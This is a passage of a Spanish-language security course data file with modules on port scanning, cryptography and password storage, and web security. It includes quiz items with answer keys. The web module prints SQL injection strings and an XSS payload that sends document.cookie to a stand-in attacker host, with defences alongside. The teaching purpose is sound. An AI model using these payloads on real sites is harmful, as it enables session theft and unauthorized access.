<p>Después del escaneo viene la <b>enumeración</b>: preguntar a cada servicio qué programa y qué versión es. Un encabezado como <code>Server: Apache/2.4.29</code> le dice al atacante qué vulnerabilidades conocidas buscar.</p>
<details class="pensar"><summary>🤔 Piensa: un escaneo a un servidor web muestra 80 y 443 abiertos, 22 filtrado y 3306 abierto. ¿Qué te preocupa más?</summary>
<p>El <b>3306</b>: es el puerto de MySQL. Una base de datos no debería estar expuesta a Internet; solo el servidor web debería hablarle, por la red interna. El 22 filtrado está bien: SSH existe pero el firewall solo lo deja pasar desde ciertas IP.</p></details>
<div class="callout"><b>⚖️ Importante:</b> escanear equipos ajenos sin permiso puede ser ilegal o violar el contrato de tu proveedor de Internet. Practica en tu propia red de laboratorio, en máquinas virtuales tuyas o en plataformas hechas para eso.</div>

<h3 class="prof">Los puertos que hay que conocer de memoria</h3>
<table class="t"><tr><th>Puerto</th><th>Servicio</th><th>Comentario de seguridad</th></tr>
<tr><td>21</td><td>FTP</td><td>Usuario y contraseña viajan en texto claro</td></tr>
<tr><td>22</td><td>SSH</td><td>Seguro si se usan llaves y se limita quién entra</td></tr>
<tr><td>23</td><td>Telnet</td><td>Todo en texto claro: no se debe usar</td></tr>
<tr><td>25</td><td>SMTP</td><td>Correo; mal configurado sirve para mandar spam</td></tr>
<tr><td>53</td><td>DNS</td><td>Se abusa para amplificar ataques y para sacar datos</td></tr>
<tr><td>80 / 443</td><td>HTTP / HTTPS</td><td>La puerta de casi todas las aplicaciones web</td></tr>
<tr><td>139 / 445</td><td>SMB (archivos de Windows)</td><td>Vía clásica de propagación de gusanos y ransomware</td></tr>
<tr><td>161</td><td>SNMP</td><td>Las comunidades «public» y «private» revelan la configuración</td></tr>
<tr><td>3306 / 1433</td><td>MySQL / SQL Server</td><td>Nunca deberían estar expuestos a Internet</td></tr>
<tr><td>3389</td><td>Escritorio remoto (RDP)</td><td>Blanco preferido de fuerza bruta y ransomware</td></tr></table>

<h3 class="prof">Capturar y leer el tráfico</h3>
<p>Un <b>analizador de protocolos</b> (como Wireshark o <code>tcpdump</code> en la terminal) captura los paquetes que pasan por una interfaz y los muestra capa por capa, exactamente como en el modelo OSI que estudiaste. Sirve para:</p>
<ul>
<li>Ver que Telnet, FTP o HTTP mandan las contraseñas en texto claro.</li>
<li>Diagnosticar fallos (un DHCP que no responde, un saludo TCP que se corta).</li>
<li>Investigar un incidente: a qué IP habló un equipo infectado.</li>
</ul>
<p>Filtros útiles: <code>tcp.port == 23</code>, <code>http.request</code>, <code>dns</code>, <code>ip.addr == 10.0.0.5</code>, o en tcpdump <code>tcpdump -i eth0 port 53</code>. En una red conmutada solo ves tu propio tráfico y las difusiones; para ver el de otros hace falta un puerto espejo (SPAN) en el switch o un ataque de capa 2.</p>
<details class="pensar"><summary>🤔 Piensa: en una captura ves cientos de paquetes SYN desde una IP hacia puertos distintos de un servidor, uno tras otro. ¿Qué está pasando?</summary>
<p>Un <b>escaneo de puertos</b>. Si los SYN fueran todos al mismo puerto desde miles de IP distintas, sería un <b>ataque de inundación SYN</b> (denegación de servicio), que intenta agotar las conexiones a medio abrir del servidor.</p></details>

<h3 class="prof">Ataques en la red local</h3>
<p>Dentro de la LAN, muchos protocolos confían ciegamente en lo que reciben. Ya los viste en la fase de redes empresariales; aquí está el lado del atacante:</p>
<table class="t"><tr><th>Ataque</th><th>Cómo funciona</th><th>Defensa en el switch</th></tr>
<tr><td>Envenenamiento ARP</td><td>El atacante dice «la IP de la puerta de enlace es mi MAC» y se pone en medio de todo el tráfico</td><td>Dynamic ARP Inspection (DAI)</td></tr>
<tr><td>DHCP falso</td><td>Un servidor DHCP del atacante reparte su propia IP como puerta de enlace o DNS</td><td>DHCP snooping</td></tr>
<tr><td>Inundación de la tabla MAC</td><td>Miles de MAC falsas llenan la tabla y el switch reenvía todo como un hub</td><td>Port security</td></tr>
<tr><td>Salto de VLAN</td><td>Negociar un troncal o usar doble etiqueta para llegar a otra VLAN</td><td>Puertos de acceso fijos, <code>nonegotiate</code>, VLAN nativa sin usar</td></tr></table>
<p>El patrón es siempre el mismo: lo que no se autentica se puede falsificar. Por eso los protocolos modernos agregan autenticación y cifrado.</p>
<div class="lab-box"><b>🧪 En el laboratorio:</b> en el <i>Laboratorio de switches</i> conecta el «portátil extraño» y comprueba cómo port security apaga el puerto. Es la defensa contra la inundación de MAC y contra equipos no autorizados.</div>

<h3 class="prof">Ver al atacante desde la defensa</h3>
<ul>
<li><b>Firewall</b>: deja pasar solo lo necesario. Regla de oro: denegar todo y permitir por excepción.</li>
<li><b>IDS / IPS</b>: un sistema de detección (o prevención) de intrusos compara el tráfico con firmas de ataques conocidos y con comportamientos raros. El IDS avisa; el IPS además bloquea.</li>
<li><b>Segmentación</b>: separar en VLAN y zonas (usuarios, servidores, invitados, cámaras) limita el movimiento lateral.</li>
<li><b>NetFlow y registros</b>: quién habló con quién, cuánto y cuándo. Un equipo de contabilidad que manda 20 GB de madrugada a otro país es una señal.</li>
<li><b>Señuelos</b> (<i>honeypots</i>): equipos falsos que nadie debería tocar; cualquier conexión a ellos es sospechosa.</li>
</ul>
<div class="recuerda"><b>📌 Recuerda</b><ul><li>Cadena de ataque: reconocimiento, escaneo, acceso, escalada, movimiento lateral, persistencia y objetivo.</li><li>SYN-ACK = abierto, RST = cerrado, silencio = filtrado.</li><li>Telnet, FTP y HTTP mandan credenciales en texto claro.</li><li>ARP, DHCP y la tabla MAC se protegen con DAI, DHCP snooping y port security.</li><li>Escanea solo lo que es tuyo o tienes permiso de probar.</li></ul></div>`,
    formulas: [["Saludo TCP", "SYN → SYN-ACK → ACK · escaneo SYN: SYN → SYN-ACK → RST"], ["Puertos conocidos", "0 – 1023 bien conocidos · 1024 – 49151 registrados · 49152 – 65535 dinámicos"], ["Tiempo de un escaneo", "t ≈ hosts × puertos ÷ paquetes por segundo  (254 × 1000 ÷ 1000 ≈ 4,2 min)"]],
    ejemplo: `<p><b>Leer el resultado de un escaneo de tu propio servidor de laboratorio.</b></p>
<pre>PUERTO    ESTADO     SERVICIO   VERSIÓN
22/tcp    abierto    ssh        OpenSSH 8.9
23/tcp    abierto    telnet
80/tcp    abierto    http       Apache 2.4.52
3306/tcp  abierto    mysql      MySQL 8.0
8080/tcp  filtrado</pre>
<p>Decisiones: apagar <b>Telnet</b> (texto claro) y dejar solo SSH con llaves; limitar <b>MySQL</b> a la red interna con el firewall; redirigir el 80 al 443 con HTTPS; y averiguar qué es el 8080 antes de decidir. Después, repetir el escaneo para comprobar que el cambio quedó.</p>`,
    error: "Confiar en que un servicio está protegido porque usa un puerto «raro» (por ejemplo SSH en el 2222): un escaneo completo lo encuentra en segundos. Eso es seguridad por oscuridad.",
    quiz: [
      { q: "¿Qué indica una respuesta SYN-ACK a un escaneo SYN?", o: ["El puerto está abierto", "El puerto está cerrado", "El puerto está filtrado", "El equipo está apagado"], a: 0, d: 1, e: "Un RST indicaría cerrado y el silencio, filtrado." },
      { q: "¿Qué protocolo manda usuario y contraseña en texto claro y debería reemplazarse por SSH?", o: ["Telnet", "HTTPS", "SFTP", "IPsec"], a: 0, d: 1, e: "Cualquiera que capture el tráfico ve las credenciales." },
      { q: "¿Qué es OSINT?", o: ["Reunir información de fuentes públicas sin tocar al objetivo", "Un tipo de firewall", "Un escaneo de puertos agresivo", "Un protocolo de cifrado"], a: 0, d: 1, e: "Es reconocimiento pasivo." },
      { q: "¿Qué ataque hace que un atacante se ponga en medio del tráfico diciendo que su MAC es la de la puerta de enlace?", o: ["Envenenamiento ARP", "Inundación SYN", "Inyección SQL", "Salto de VLAN"], a: 0, d: 2, e: "Se frena con Dynamic ARP Inspection." },
      { q: "¿Qué puerto usa SMB, muy usado por gusanos y ransomware?", o: ["445", "443", "25", "161"], a: 0, d: 2, e: "También 139 en versiones antiguas." },
      { q: "¿Cuál es la diferencia entre un IDS y un IPS?", o: ["El IDS solo avisa; el IPS además bloquea", "El IDS cifra y el IPS no", "Son lo mismo", "El IPS solo funciona en Wi-Fi"], a: 0, d: 2, e: "El IPS va en línea con el tráfico." },
      { q: "¿Por qué escanear UDP es más lento y ambiguo que TCP?", o: ["UDP no tiene saludo, así que el silencio puede ser abierto o filtrado", "UDP usa más puertos", "UDP está cifrado", "Los firewalls no filtran UDP"], a: 0, d: 3, e: "Solo una respuesta ICMP de «puerto inalcanzable» confirma que está cerrado." },
      { q: "En una red conmutada, ¿qué necesitas para capturar el tráfico de otro equipo de forma legítima?", o: ["Un puerto espejo (SPAN) en el switch", "Poner tu tarjeta en modo promiscuo y nada más", "Una IP en la misma subred", "Desactivar el firewall"], a: 0, d: 3, e: "El switch solo te manda tu tráfico y las difusiones." },
      { q: "Un equipo de contabilidad envía 20 GB de madrugada a una IP extranjera. ¿Qué fase de la cadena de ataque sugiere?", o: ["El objetivo: robo (exfiltración) de datos", "Reconocimiento", "Escaneo", "Acceso inicial"], a: 0, d: 4, e: "Por eso se vigilan los flujos de salida, no solo los de entrada." },
    ],
  },

  {
    id: "m52", fase: 8, icono: "🔐", titulo: "Criptografía práctica",
    resumen: "Cifrado simétrico y asimétrico, funciones hash, firmas digitales, certificados y TLS, y cómo se deben guardar las contraseñas (sal, bcrypt, Argon2) para resistir una filtración.",
    lab: "web",
    teoria: `
<p>La criptografía es la herramienta que hace posible casi todo lo demás: HTTPS, las VPN, el Wi-Fi WPA3, las firmas electrónicas y el almacenamiento seguro de contraseñas. No hace falta ser matemática para usarla bien, pero sí entender qué problema resuelve cada pieza y cuáles son los errores típicos.</p>

<h3 class="prof">Cuatro piezas, cuatro problemas</h3>
<table class="t"><tr><th>Pieza</th><th>Problema que resuelve</th><th>Ejemplos actuales</th></tr>
<tr><td><b>Cifrado simétrico</b></td><td>Confidencialidad rápida con una sola clave compartida</td><td>AES-256, ChaCha20</td></tr>
<tr><td><b>Cifrado asimétrico</b></td><td>Intercambiar claves y firmar sin haber compartido un secreto antes</td><td>RSA, curvas elípticas (ECDH, Ed25519)</td></tr>
<tr><td><b>Hash</b></td><td>Integridad: una «huella digital» de tamaño fijo</td><td>SHA-256, SHA-3</td></tr>
<tr><td><b>Firma digital</b></td><td>Autenticidad y no repudio</td><td>RSA-PSS, ECDSA, Ed25519</td></tr></table>

<h3 class="prof">Cifrado simétrico: una sola llave</h3>
<p>La misma clave cifra y descifra. Es muy rápido (los procesadores modernos tienen instrucciones especiales para AES) y se usa para cifrar casi todos los datos: discos, archivos, el tráfico de una VPN.</p>
<p>Su problema es <b>repartir la clave</b>: si tengo que mandarte la clave por la misma red que vigila el atacante, no sirve. Con <i>n</i> personas que quieren hablar en parejas harían falta <i>n(n − 1)/2</i> claves distintas; con 100 personas, 4950.</p>
<p>Hoy se usa en <b>modos autenticados</b> como <b>AES-GCM</b> o <b>ChaCha20-Poly1305</b>, que además de cifrar detectan si alguien alteró el mensaje. El modo ECB, que cifra cada bloque igual, es un error clásico: deja ver los patrones de los datos.</p>

<h3 class="prof">Cifrado asimétrico: candado público, llave privada</h3>
<p>Cada persona tiene un <b>par de claves</b> relacionadas matemáticamente:</p>
<ul>
<li>La <b>clave pública</b> se reparte a todo el mundo, como un candado abierto que cualquiera puede cerrar.</li>
<li>La <b>clave privada</b> no sale nunca de su dueño. Es la única llave que abre ese candado.</li>
</ul>
<p>Si quiero mandarte un secreto, lo cierro con tu clave pública y solo tú lo abres. Es lento, así que en la práctica se usa para acordar una <b>clave simétrica</b> de sesión, y luego todo el tráfico va con AES. A esto se le llama <b>cifrado híbrido</b> y es lo que hace TLS.</p>
<details class="pensar"><summary>🤔 Piensa: con cifrado asimétrico, ¿cuántas claves hacen falta para que 100 personas se comuniquen en privado entre todas?</summary>
<p>Solo <b>200</b>: un par (pública y privada) por persona. Con cifrado simétrico harían falta 4950 claves secretas compartidas. Esa es la gran ventaja del asimétrico.</p></details>

<h3 class="prof">Funciones hash: la huella digital</h3>
<p>Un hash toma cualquier dato (una letra o una película) y devuelve un resumen de tamaño fijo. SHA-256 siempre da 256 bits, 64 caracteres hexadecimales. Un buen hash cumple:</p>
<ol>
<li><b>Determinista</b>: el mismo dato siempre da el mismo hash.</li>
<li><b>Efecto avalancha</b>: cambiar una letra cambia la mitad de los bits del resultado.</li>
<li><b>Unidireccional</b>: no se puede reconstruir el dato a partir del hash.</li>
<li><b>Resistente a colisiones</b>: es impráctico encontrar dos datos distintos con el mismo hash.</li>
</ol>
<p>Usos: verificar que un archivo descargado no fue alterado (comparas su SHA-256 con el publicado), firmas digitales, cadenas de bloques y guardar contraseñas. <b>MD5 y SHA-1 están rotos</b> para seguridad: ya se fabrican colisiones a propósito.</p>
<details class="pensar"><summary>🤔 Piensa: si un hash es irreversible, ¿cómo «descifra» un atacante el hash de una contraseña filtrada?</summary>
<p>No lo revierte: <b>adivina</b>. Calcula el hash de millones de contraseñas candidatas (un diccionario) y compara. Si «Primavera2026» da el mismo hash, encontró la contraseña. Por eso las contraseñas comunes caen en segundos aunque el hash sea perfecto.</p></details>

<h3 class="prof">Guardar contraseñas bien: sal y hashes lentos</h3>
<p>Un sistema nunca debe guardar la contraseña, sino algo que permita comprobarla. La evolución, de peor a mejor:</p>
<table class="t"><tr><th>Cómo se guarda</th><th>Problema</th></tr>
<tr><td>Texto claro</td><td>Una filtración expone todas las contraseñas tal cual</td></tr>
<tr><td>Base64 o cifrado reversible</td><td>Quien tenga la clave, o nadie si es Base64, las recupera todas</td></tr>
<tr><td>SHA-256 sin sal</td><td>Dos usuarios con la misma contraseña tienen el mismo hash; tablas precalculadas y diccionarios las rompen rápido</td></tr>
<tr><td>SHA-256 con sal</td><td>Mejor, pero sigue siendo rápido: una tarjeta gráfica prueba miles de millones por segundo</td></tr>
<tr><td><b>bcrypt, scrypt o Argon2 con sal</b></td><td>Lo correcto: lentos a propósito y configurables</td></tr></table>
<p>La <b>sal</b> es un valor aleatorio distinto para cada usuario que se mezcla con la contraseña antes del hash. Hace que dos contraseñas iguales den hashes distintos e inutiliza las tablas precalculadas. Los algoritmos <b>lentos</b> como <b>Argon2id</b> (el recomendado hoy) o <b>bcrypt</b> tardan, por ejemplo, 100 milisegundos por intento: imperceptible para un usuario que inicia sesión, desastroso para un atacante que quiere probar mil millones de candidatas.</p>
<div class="lab-box"><b>🧪 En el laboratorio:</b> en la pestaña <i>Contraseñas</i> del <i>Laboratorio de seguridad web</i> tienes el hash SHA-256 sin sal de una clienta filtrado. Atácalo con un diccionario y mira cuántos intentos bastan. Luego usa el medidor para crear una contraseña que resista.</div>

<h3 class="prof">Firmas digitales y certificados</h3>
<p>Una <b>firma digital</b> funciona al revés que el cifrado: el dueño firma el hash de un documento con su clave <b>privada</b> y cualquiera comprueba la firma con su clave <b>pública</b>. Si el documento cambia una coma, la firma ya no coincide. Da integridad, autenticidad y no repudio.</p>
<p>Pero ¿cómo sé que una clave pública es de verdad de mi banco y no de un impostor? Para eso existen los <b>certificados</b> X.509: un documento que dice «esta clave pública pertenece a <code>www.mibanco.hn</code>», firmado por una <b>autoridad de certificación</b> (CA) en la que tu navegador ya confía. Esa red de confianza se llama <b>PKI</b> (infraestructura de clave pública).</p>

<h3 class="prof">TLS: lo que pasa cuando ves el candado</h3>
<p>HTTPS es HTTP dentro de <b>TLS</b>. En TLS 1.3 el saludo es así, simplificado:</p>
<ol>
<li>El navegador saluda, dice qué algoritmos soporta y manda su parte de un intercambio de claves (ECDHE).</li>
<li>El servidor responde con su parte del intercambio y con su <b>certificado</b>, firmado por una CA.</li>
<li>El navegador comprueba el certificado: firma válida, nombre correcto, fecha vigente, no revocado.</li>
<li>Ambos calculan la misma <b>clave de sesión</b> sin haberla enviado nunca por la red.</li>
<li>Desde aquí, todo va cifrado con AES-GCM o ChaCha20.</li>
</ol>
<p>Como las claves de sesión son efímeras, aunque mañana roben la clave privada del servidor no podrán descifrar el tráfico grabado hoy. Eso se llama <b>secreto perfecto hacia adelante</b> (<i>forward secrecy</i>).</p>
<details class="pensar"><summary>🤔 Piensa: el candado de HTTPS aparece en una página de phishing que imita a tu banco. ¿El candado miente?</summary>
<p>No. El candado solo garantiza que la conexión con <b>ese</b> dominio está cifrada y que el certificado es de <b>ese</b> dominio. Si el dominio es <code>mibanco-seguro.com</code> en lugar de <code>mibanco.hn</code>, la conexión cifrada es con el estafador. Hay que mirar el nombre, no solo el candado.</p></details>

<h3 class="prof">Errores que rompen la mejor criptografía</h3>
<ul>
<li><b>Inventar tu propio cifrado</b>. Usa bibliotecas probadas.</li>
<li><b>Guardar la clave junto a los datos cifrados</b>, por ejemplo en el mismo repositorio de código.</li>
<li><b>Usar algoritmos rotos</b>: MD5, SHA-1, DES, RC4, el modo ECB.</li>
<li><b>Ignorar los avisos de certificado</b> del navegador: es exactamente lo que necesita un atacante en medio.</li>
<li><b>Generar claves con números poco aleatorios</b>.</li>
</ul>
<p>Mirando al futuro: un computador cuántico grande podría romper RSA y las curvas elípticas actuales. Por eso ya se están adoptando algoritmos <b>poscuánticos</b> como ML-KEM, que algunos navegadores usan en TLS combinados con los clásicos.</p>
<div class="recuerda"><b>📌 Recuerda</b><ul><li>Simétrico (AES) para cifrar datos rápido; asimétrico (RSA, curvas) para acordar claves y firmar.</li><li>Un hash no se revierte, se adivina; MD5 y SHA-1 ya no sirven.</li><li>Contraseñas: sal única y un hash lento (Argon2id o bcrypt).</li><li>Firma con la privada, verifica con la pública.</li><li>El candado de HTTPS cifra la conexión, no garantiza que el sitio sea honesto.</li></ul></div>`,
    formulas: [["Claves simétricas para n personas", "n(n − 1) ÷ 2  (100 personas → 4950) · asimétricas: 2n"], ["Espacio de búsqueda", "combinaciones = (tamaño del alfabeto)^(longitud)  · bits = longitud × log₂(alfabeto)"], ["Tiempo medio de fuerza bruta", "t ≈ combinaciones ÷ (2 × intentos por segundo)"]],
    ejemplo: `<p><b>¿Cuánto resiste una contraseña de 8 caracteres frente a una de 16?</b></p>
<p>Con minúsculas, mayúsculas y números el alfabeto tiene 62 símbolos.</p>
<ul><li>8 caracteres: 62⁸ ≈ 2,2 × 10¹⁴ combinaciones (≈ 48 bits). A 10¹⁰ intentos por segundo contra SHA-256, en promedio: 2,2 × 10¹⁴ ÷ (2 × 10¹⁰) ≈ <b>3 horas</b>.</li>
<li>16 caracteres: 62¹⁶ ≈ 4,8 × 10²⁸ (≈ 95 bits). Al mismo ritmo: ≈ <b>7,6 × 10¹⁰ años</b>.</li></ul>
<p>Si el sistema usa bcrypt y el atacante solo prueba 10⁵ por segundo, hasta la de 8 caracteres pasa de 3 horas a unos <b>35 años</b>. La longitud y un hash lento se multiplican.</p>`,
    error: "Pensar que «encriptar» las contraseñas con un algoritmo reversible o codificarlas en Base64 las protege: deben guardarse con un hash lento y sal, nunca de forma que se puedan recuperar.",
    quiz: [
      { q: "¿Qué tipo de cifrado usa la misma clave para cifrar y descifrar?", o: ["Simétrico", "Asimétrico", "Hash", "Firma digital"], a: 0, d: 1, e: "AES es el ejemplo más usado." },
      { q: "¿Con qué clave se firma un documento digitalmente?", o: ["Con la clave privada del firmante", "Con la clave pública del firmante", "Con la clave pública del receptor", "Con un hash MD5"], a: 0, d: 1, e: "Cualquiera la verifica con la clave pública del firmante." },
      { q: "¿Cuál de estos algoritmos ya NO se considera seguro?", o: ["MD5", "SHA-256", "AES-256", "Argon2id"], a: 0, d: 1, e: "Se pueden fabricar colisiones de MD5 a propósito." },
      { q: "¿Para qué sirve la sal en el almacenamiento de contraseñas?", o: ["Para que contraseñas iguales den hashes distintos e inutilizar tablas precalculadas", "Para poder descifrar la contraseña después", "Para que el hash sea más corto", "Para cifrar la base de datos"], a: 0, d: 2, e: "Es un valor aleatorio distinto por usuario." },
      { q: "¿Qué garantiza el candado de HTTPS?", o: ["Que la conexión con ese dominio está cifrada y su certificado es válido", "Que el sitio es honesto", "Que el sitio no tiene virus", "Que el sitio es del gobierno"], a: 0, d: 2, e: "Una página de phishing también puede tener candado." },
      { q: "¿Por qué TLS usa cifrado asimétrico solo al principio y simétrico después?", o: ["El asimétrico es lento; se usa para acordar una clave y AES cifra el resto", "El simétrico es más seguro", "Por compatibilidad con HTTP", "El asimétrico no puede cifrar"], a: 0, d: 2, e: "Es el cifrado híbrido." },
      { q: "¿Cuántas claves secretas compartidas necesitan 50 personas para comunicarse en parejas con cifrado simétrico?", o: ["1225", "100", "2500", "50"], a: 0, d: 3, e: "n(n − 1)/2 = 50 × 49 / 2." },
      { q: "¿Qué es el secreto perfecto hacia adelante (forward secrecy)?", o: ["Que robar la clave privada del servidor después no permite descifrar sesiones pasadas", "Que los mensajes se borran solos", "Que el certificado nunca caduca", "Que la clave privada viaja cifrada"], a: 0, d: 3, e: "Se logra con intercambios de claves efímeros (ECDHE)." },
      { q: "¿Cuál es hoy la opción recomendada para guardar contraseñas?", o: ["Argon2id con sal", "SHA-256 sin sal", "AES-256 con una clave fija", "Base64"], a: 0, d: 4, e: "bcrypt y scrypt también son aceptables; lo clave es que sea lento y con sal." },
    ],
  },

  {
    id: "m53", fase: 8, icono: "🕸️", titulo: "Seguridad web I: HTTP, sesiones, inyección SQL y XSS",
    resumen: "Cómo funciona una aplicación web por dentro (peticiones, respuestas, cookies y sesiones), el OWASP Top 10 y los dos fallos más clásicos: la inyección SQL y el cross-site scripting.",
    lab: "web",
    teoria: `
<p>La mayoría de los ataques que llegan a las noticias entran por una <b>aplicación web</b>: una tienda, un portal de estudiantes, una API de un banco. Para encontrar y arreglar esos fallos primero hay que entender cómo habla un navegador con un servidor.</p>

<h3 class="prof">HTTP: preguntas y respuestas en texto</h3>
<p>Cada clic genera una <b>petición</b> HTTP y el servidor devuelve una <b>respuesta</b>. Las dos son texto que se puede leer:</p>
<pre>POST /login HTTP/1.1
Host: tienda.ejemplo.hn
Cookie: idioma=es
Content-Type: application/x-www-form-urlencoded

usuario=ana&amp;clave=Secreto123</pre>
<pre>HTTP/1.1 302 Found
Set-Cookie: sesion=8f3a91c2e7; HttpOnly; Secure; SameSite=Lax
Location: /mi-cuenta</pre>
<table class="t"><tr><th>Método</th><th>Uso</th></tr>
<tr><td>GET</td><td>Pedir algo; los datos van en la URL (<code>?id=5</code>)</td></tr>
<tr><td>POST</td><td>Enviar datos en el cuerpo (formularios, inicios de sesión)</td></tr>
<tr><td>PUT / PATCH / DELETE</td><td>Cambiar o borrar recursos, típico de las API</td></tr></table>
<table class="t"><tr><th>Código</th><th>Significado</th></tr>
<tr><td>200</td><td>Todo bien</td></tr>
<tr><td>301 / 302</td><td>Redirección</td></tr>
<tr><td>401 / 403</td><td>No autenticado / prohibido</td></tr>
<tr><td>404</td><td>No existe</td></tr>
<tr><td>500</td><td>Error del servidor (a veces revela demasiado)</td></tr></table>
<p>La regla más importante de la seguridad web sale de aquí: <b>todo lo que llega del navegador lo controla el usuario</b>. Los campos ocultos, las cookies, los encabezados, el precio que «manda» el formulario: todo se puede cambiar con las herramientas de desarrollador del navegador o con un proxy de interceptación. Las validaciones en JavaScript ayudan a la experiencia de uso, pero la seguridad se decide en el servidor.</p>

<h3 class="prof">Cookies y sesiones: cómo te recuerda el sitio</h3>
<p>HTTP no tiene memoria: cada petición es independiente. Para saber que eres tú, después de iniciar sesión el servidor te da un <b>identificador de sesión</b> en una cookie, y el navegador lo manda en cada petición. Quien tenga ese valor <b>es</b> tú para el sitio. Por eso las cookies de sesión llevan atributos de protección:</p>
<ul>
<li><b>HttpOnly</b>: JavaScript no puede leerla (frena el robo por XSS).</li>
<li><b>Secure</b>: solo viaja por HTTPS.</li>
<li><b>SameSite</b>: no se envía en peticiones que vienen de otros sitios (frena el CSRF).</li>
</ul>
<p>Muchas API modernas usan <b>tokens</b> (por ejemplo JWT) en lugar de cookies. Un JWT es un JSON firmado; está codificado en Base64, no cifrado, así que nunca debe llevar secretos adentro.</p>
<details class="pensar"><summary>🤔 Piensa: un atacante consigue copiar tu cookie de sesión de un banco. ¿Necesita tu contraseña?</summary>
<p>No. Con la cookie ya está dentro de tu sesión hasta que caduque o cierres sesión. Por eso cerrar sesión, que las sesiones expiren y que la cookie tenga HttpOnly y Secure importan tanto. Los sitios serios además piden la contraseña o un segundo factor de nuevo para acciones delicadas.</p></details>

<h3 class="prof">El OWASP Top 10</h3>
<p>OWASP es una fundación abierta que publica la lista de los riesgos más comunes en aplicaciones web. La versión más usada agrupa:</p>
<ol>
<li><b>Control de acceso roto</b> (ver o hacer lo que no te corresponde).</li>
<li><b>Fallos criptográficos</b> (datos sensibles sin cifrar, algoritmos débiles).</li>
<li><b>Inyección</b> (SQL, comandos del sistema, XSS).</li>
<li><b>Diseño inseguro</b>.</li>
<li><b>Configuración insegura</b> (errores detallados, cuentas por defecto).</li>
<li><b>Componentes vulnerables o desactualizados</b>.</li>
<li><b>Fallos de identificación y autenticación</b>.</li>
<li><b>Fallos de integridad del software y los datos</b>.</li>
<li><b>Fallos de registro y monitoreo</b>.</li>
<li><b>Falsificación de peticiones del lado del servidor</b> (SSRF).</li>
</ol>
<p>Este tema cubre la inyección; el siguiente, el control de acceso, la autenticación y el SSRF.</p>

<h3 class="prof">Inyección SQL: cuando los datos se vuelven código</h3>
<p>Imagina un inicio de sesión programado así:</p>
<pre>consulta = "SELECT * FROM usuarios WHERE usuario = '" + usuario + "' AND clave = '" + clave + "'"</pre>
<p>El programador espera que escribas <code>ana</code>. Pero si escribes <code>admin' -- </code>, la consulta queda:</p>
<pre>SELECT * FROM usuarios WHERE usuario = 'admin' -- ' AND clave = '...'</pre>
<p>La comilla cierra el texto antes de tiempo y <code>--</code> convierte el resto en un comentario. La condición de la contraseña desaparece y entras como administrador sin saberla. Ese es el corazón de la inyección: <b>el programa mezcla datos del usuario con código</b> y el usuario logra escribir código.</p>
<p>Variantes que vas a ver:</p>
<ul>
<li><code>' OR '1'='1</code>: hace que la condición sea siempre verdadera.</li>
<li><b>UNION</b>: añade una segunda consulta para sacar datos de otras tablas.</li>
<li><b>A ciegas</b>: la página no muestra datos, pero responde distinto (o tarda más) según si una condición es verdadera, y el atacante deduce la información pregunta por pregunta.</li>
<li><b>Basada en errores</b>: un mensaje de error de la base de datos revela su estructura. Por eso un error SQL visible ya es un hallazgo.</li>
</ul>
<div class="lab-box"><b>🧪 En el laboratorio:</b> en la pestaña <i>Inicio de sesión</i> del <i>Laboratorio de seguridad web</i> verás en vivo cómo se arma la consulta con lo que escribes. Entra como admin sin su contraseña y luego activa la consulta preparada.</div>

<h3 class="prof">La defensa: consultas preparadas</h3>
<p>La solución de verdad no es «quitar las comillas», sino separar el código de los datos con <b>consultas parametrizadas</b> (también llamadas preparadas):</p>
<pre>consulta = "SELECT * FROM usuarios WHERE usuario = ? AND clave_hash = ?"
db.ejecutar(consulta, [usuario, hash_de(clave)])</pre>
<p>La base de datos recibe la estructura de la consulta por un lado y los valores por otro. Escribas lo que escribas, <code>admin' --</code> se trata como un nombre de usuario raro, nunca como código. A eso se suman capas extra: una cuenta de base de datos con mínimos permisos, validar el formato de los datos (un número de factura solo tiene dígitos) y no mostrar errores técnicos al usuario.</p>
<details class="pensar"><summary>🤔 Piensa: un desarrollador «arregla» la inyección borrando las comillas simples de lo que escribe el usuario. ¿Por qué no basta?</summary>
<p>Porque hay inyecciones que no necesitan comillas: en un campo numérico como <code>?id=5</code>, escribir <code>5 OR 1=1</code> ya cambia la consulta. Además, los filtros caseros se saltan con codificaciones raras. Lo único robusto es que el dato nunca pueda convertirse en código: consultas preparadas.</p></details>

<h3 class="prof">XSS: inyección en el navegador de la víctima</h3>
<p>El <b>cross-site scripting</b> es la misma idea que la inyección SQL, pero el código inyectado es <b>JavaScript</b> y se ejecuta en el navegador de otros usuarios. Si una página muestra los comentarios tal cual los escribió la gente, y alguien comenta:</p>
<pre>&lt;img src=x onerror="fetch('https://atacante.example/?c='+document.cookie)"&gt;</pre>
<p>cada persona que abra la página ejecutará ese código: la imagen no carga, se dispara <code>onerror</code> y la cookie de la víctima viaja al atacante. Con XSS también se puede cambiar el contenido de la página, mostrar un formulario falso o hacer acciones en nombre de la víctima.</p>
<table class="t"><tr><th>Tipo</th><th>Dónde vive el código</th><th>Ejemplo</th></tr>
<tr><td><b>Almacenado</b></td><td>Se guarda en el servidor y afecta a todos los que vean la página</td><td>Un comentario, un nombre de perfil</td></tr>
<tr><td><b>Reflejado</b></td><td>Viene en la URL y el servidor lo devuelve en la respuesta</td><td><code>/buscar?q=&lt;script&gt;…</code> enviado a la víctima en un enlace</td></tr>
<tr><td><b>Basado en DOM</b></td><td>El propio JavaScript de la página lo inserta sin pasar por el servidor</td><td><code>elemento.innerHTML = location.hash</code></td></tr></table>

<h3 class="prof">Defensas contra XSS</h3>
<ul>
<li><b>Escapar la salida</b> según el contexto: convertir <code>&lt;</code> en <code>&amp;lt;</code>, <code>&gt;</code> en <code>&amp;gt;</code> y las comillas en entidades antes de meter un dato en HTML. Así el navegador lo muestra como texto y no lo ejecuta. Los marcos modernos (React, Vue, Angular) lo hacen por defecto.</li>
<li><b>Evitar <code>innerHTML</code></b> con datos del usuario; usar <code>textContent</code>.</li>
<li><b>Content Security Policy (CSP)</b>: un encabezado que le dice al navegador de qué orígenes puede cargar scripts y que prohíbe el JavaScript dentro del HTML. Aunque se cuele una inyección, el navegador se niega a ejecutarla.</li>
<li><b>Cookies HttpOnly</b>: aunque haya XSS, el script no puede leer la cookie de sesión.</li>
<li>Si de verdad hay que permitir algo de HTML (un editor de texto enriquecido), pasarlo por un <b>sanitizador</b> probado.</li>
</ul>
<details class="pensar"><summary>🤔 Piensa: ¿por qué validar la entrada («no se permiten los signos &lt; ni &gt;») no es suficiente contra XSS?</summary>
